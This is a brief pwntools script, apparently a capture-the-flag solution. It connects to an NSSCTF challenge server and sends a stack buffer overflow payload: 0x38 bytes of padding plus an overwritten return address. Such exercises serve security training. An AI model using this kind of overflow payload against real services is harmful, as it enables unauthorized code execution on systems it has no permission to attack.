from pwn import *
context(log_level = 'debug')

q = remote("node5.anna.nssctf.cn", "29968")

# payload = b'a' * (44) + b'b'
payload = b'a' * (0x8 + 0x30) + p64(0x401220)

q.sendline(payload)
q.interactive
q.recvall()